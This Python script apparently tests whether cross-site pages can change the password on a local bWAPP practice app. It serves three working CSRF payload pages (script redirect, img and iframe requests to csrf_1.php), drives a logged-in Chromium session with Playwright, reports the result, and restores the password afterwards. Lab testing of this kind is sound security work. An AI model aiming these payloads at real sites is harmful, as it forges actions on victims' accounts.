"""Does a cross-site page change the bWAPP password in a real browser?
    python scanner/cross_site_bwapp.py --capture data/bwapp_capture2.json
bWAPP must be running on localhost:8081. The password is restored at the end."""
import argparse, threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlencode
from playwright.sync_api import sync_playwright
from bwapp_app import BwappApp

ap = argparse.ArgumentParser()
ap.add_argument("--capture", required=True)
ap.add_argument("--base", default="http://localhost:8081")
a = ap.parse_args()
app = BwappApp(a.capture, a.base)
ATTACK = a.base + "/csrf_1.php?" + urlencode(app.change_params(app.new_pw))

PAGES = {
    "/nav.html":    f"<html><body><script>location.href='{ATTACK}'</script></body></html>",
    "/img.html":    f"<html><body><img src='{ATTACK}'></body></html>",
    "/iframe.html": f"<html><body><iframe src='{ATTACK}'></iframe></body></html>",
}

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = PAGES.get(self.path)
        if body is None:
            self.send_response(404); self.end_headers(); return
        self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers()
        self.wfile.write(body.encode())
    def log_message(self, *args):
        pass

server = HTTPServer(("127.0.0.1", 9000), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()

TESTS = [
    ("cross-site, top-level navigation", "http://127.0.0.1:9000", "/nav.html"),
    ("cross-site, <img> request",        "http://127.0.0.1:9000", "/img.html"),
    ("cross-site, <iframe> request",     "http://127.0.0.1:9000", "/iframe.html"),
    ("CONTROL same-site, <img> request", "http://localhost:9000", "/img.html"),
]
try:
    app.reset()
    print("Starting password state OK:", app.restored())
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=False)
        print("Browser:", browser.version)
        ctx = browser.new_context()
        page = ctx.new_page()
        page.goto(a.base + "/login.php")
        page.fill("input[name=login]", app.user)
        page.fill("input[name=password]", app.pw)
        try:
            page.select_option("select[name=security_level]", app.login_fixed.get("security_level", "0"))
        except Exception:
            print("(could not set the security level in the form; continuing)")
        page.press("input[name=password]", "Enter")
        page.wait_for_load_state()
        if not page.url.split("?")[0].endswith("portal.php"):
            raise SystemExit(f"Browser login did not reach portal.php (page is {page.url}). Nothing was tested.")
        print("Browser login OK. Cookies:", [c["name"] for c in ctx.cookies()])
        print()
        for label, origin, path in TESTS:
            app.reset()
            attacker = ctx.new_page()
            attacker.goto(origin + path)
            attacker.wait_for_timeout(2500)
            print(f"{label:36s} password changed: {app.state_changed()}")
            attacker.close()
        browser.close()
finally:
    server.shutdown()
    app.reset()
    print("\nOriginal password restored:", app.restored())